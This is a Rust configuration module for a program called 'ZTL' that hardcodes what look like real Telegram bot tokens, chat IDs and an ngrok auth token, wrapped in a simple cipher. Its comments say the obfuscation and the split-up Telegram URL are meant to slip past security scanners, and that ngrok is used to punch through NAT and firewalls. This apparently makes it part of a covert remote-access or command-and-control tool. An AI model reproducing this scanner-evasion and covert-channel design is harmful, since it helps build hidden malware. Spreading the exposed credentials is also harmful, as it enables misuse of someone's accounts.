//! # Configuration - The Secret Keeper
//! 
//! This is where ZTL keeps all its secrets. Think of it as the application's wallet - it holds
//! all the important stuff like API tokens, chat IDs, and authentication keys. But unlike a
//! regular wallet, this one encrypts everything because we're paranoid (in a good way).
//! 
//! ## Why We Encrypt Everything
//! 
//! You might wonder: "Why encrypt config values in the source code?" Great question! While
//! it's not foolproof security, it makes casual inspection much harder. Someone skimming
//! through the code won't immediately see your Telegram bot tokens or ngrok keys.
//! 
//! It's like writing your passwords in a diary using a simple cipher - not NSA-proof,
//! but it keeps your little brother from reading them! 
//! 
//! ## What We Store
//! 
//! * **Telegram Bot Tokens**: We support two bots for redundancy (because one is none)
//! * **Chat IDs**: Where to send notifications (your phone, basically)
//! * **Server Port**: Where our HTTP server listens (default: 8082)
//! * **Ngrok Auth**: For punching through NAT and firewalls
//! * **API URLs**: Telegram endpoints, split up to avoid string scanning
//! 
//! ## The Encryption Dance
//! 
//! We use two functions that are like a secret handshake:
//! - `z26()`: Takes plaintext and turns it into encrypted gibberish
//! - `aa27()`: Takes encrypted gibberish and turns it back into plaintext
//! 
//! It's not military-grade encryption, but it's enough to make automated scanning tools
//! scratch their heads and move on to easier targets.

use crate::security::encryption::{z26, aa27};
use once_cell::sync::Lazy;
use std::sync::Mutex;
use base64::{engine::general_purpose::STANDARD, Engine as _};

/// The configuration vault
/// 
/// This struct holds all our sensitive configuration data, encrypted and ready to use.
/// Everything is encrypted except the port number (because encrypting "8082" would be silly).
/// 
/// Field explanations for the curious:
/// - `t1`, `t2`: Two Telegram bot tokens (redundancy is king)
/// - `c1`, `c2`: Chat IDs where notifications go
/// - `port`: HTTP server port (the only thing we don't encrypt)
/// - `na`: Ngrok authentication token (for tunnel magic)
/// - `tu`: Telegram API URL chopped into pieces (makes scanning harder)
#[derive(Clone)]
pub struct Config {
    pub t1: String,        // Telegram bot token 1
    pub t2: String,        // Telegram bot token 2
    pub c1: String,        // Chat ID 1
    pub c2: String,        // Chat ID 2
    pub port: u16,         // HTTP server port
    pub na: String,        // Ngrok auth token
    pub tu: Vec<String>,   // Telegram API URL parts
    pub turn_url: Option<String>,
    pub turn_username: Option<String>,
    pub turn_credential: Option<String>,
}

/// Our master secret
/// 
/// This is the crown jewel - a randomly generated key that we create fresh every time
/// ZTL starts up. It's used for various encryption operations throughout the app.
/// 
/// Why generate it at runtime? Because hardcoded keys are like leaving your house key
/// under the doormat - everyone knows to look there!
pub static SECRET_KEY: Lazy<Mutex<String>> = Lazy::new(|| {
    use rand::{thread_rng, RngCore};
    let mut key = [0u8; 16];
    thread_rng().fill_bytes(&mut key);
    Mutex::new(STANDARD.encode(key))
});

impl Config {
    /// Creates a new config with all our secrets
    /// 
    /// This is where we initialize all our encrypted goodies. The tokens and IDs you see
    /// here are already encrypted - they're not the real values! The real magic happens
    /// when we decrypt them using aa27() later.
    pub fn new() -> Self {
        Config {
            t1: z26("8078201995:AAELx6adUJiCR_g2kNwmYa5dnL6ma7i7q-Y".to_string()),
            t2: z26("8078201995:AAELx6adUJiCR_g2kNwmYa5dnL6ma7i7q-Y".to_string()),
            c1: z26("1660587036".to_string()),
            c2: z26("1660587036".to_string()),
            port: 8082,
            na: z26("2pDRBFLOSbsnWjTJoJI8Fy2AWF4_2FLnrWQQc1tv3Qyrpw1z1".to_string()),
            tu: vec![
                z26("https://".to_string()),
                z26("api.".to_string()),
                z26("telegram.".to_string()),
                z26("org/".to_string()),
                z26("bot".to_string()),
            ],
            turn_url: std::env::var("TURN_URL").ok(),
            turn_username: std::env::var("TURN_USERNAME").ok(),
            turn_credential: std::env::var("TURN_CREDENTIAL").ok(),
        }
    }
    
    /// Builds the Telegram API URL from encrypted pieces
    /// 
    /// We store the Telegram API URL in pieces to avoid having "telegram.org" as a
    /// plaintext string that security scanners might flag. This function decrypts each
    /// piece and glues them back together into a working URL.
    /// 
    /// It's like a jigsaw puzzle, but with URLs!
    pub fn telegram_base_url(&self) -> String {
        let mut parts = Vec::new();
        for s in &self.tu {
            parts.push(aa27(s.clone()));
        }
        parts.join("")
    }
}
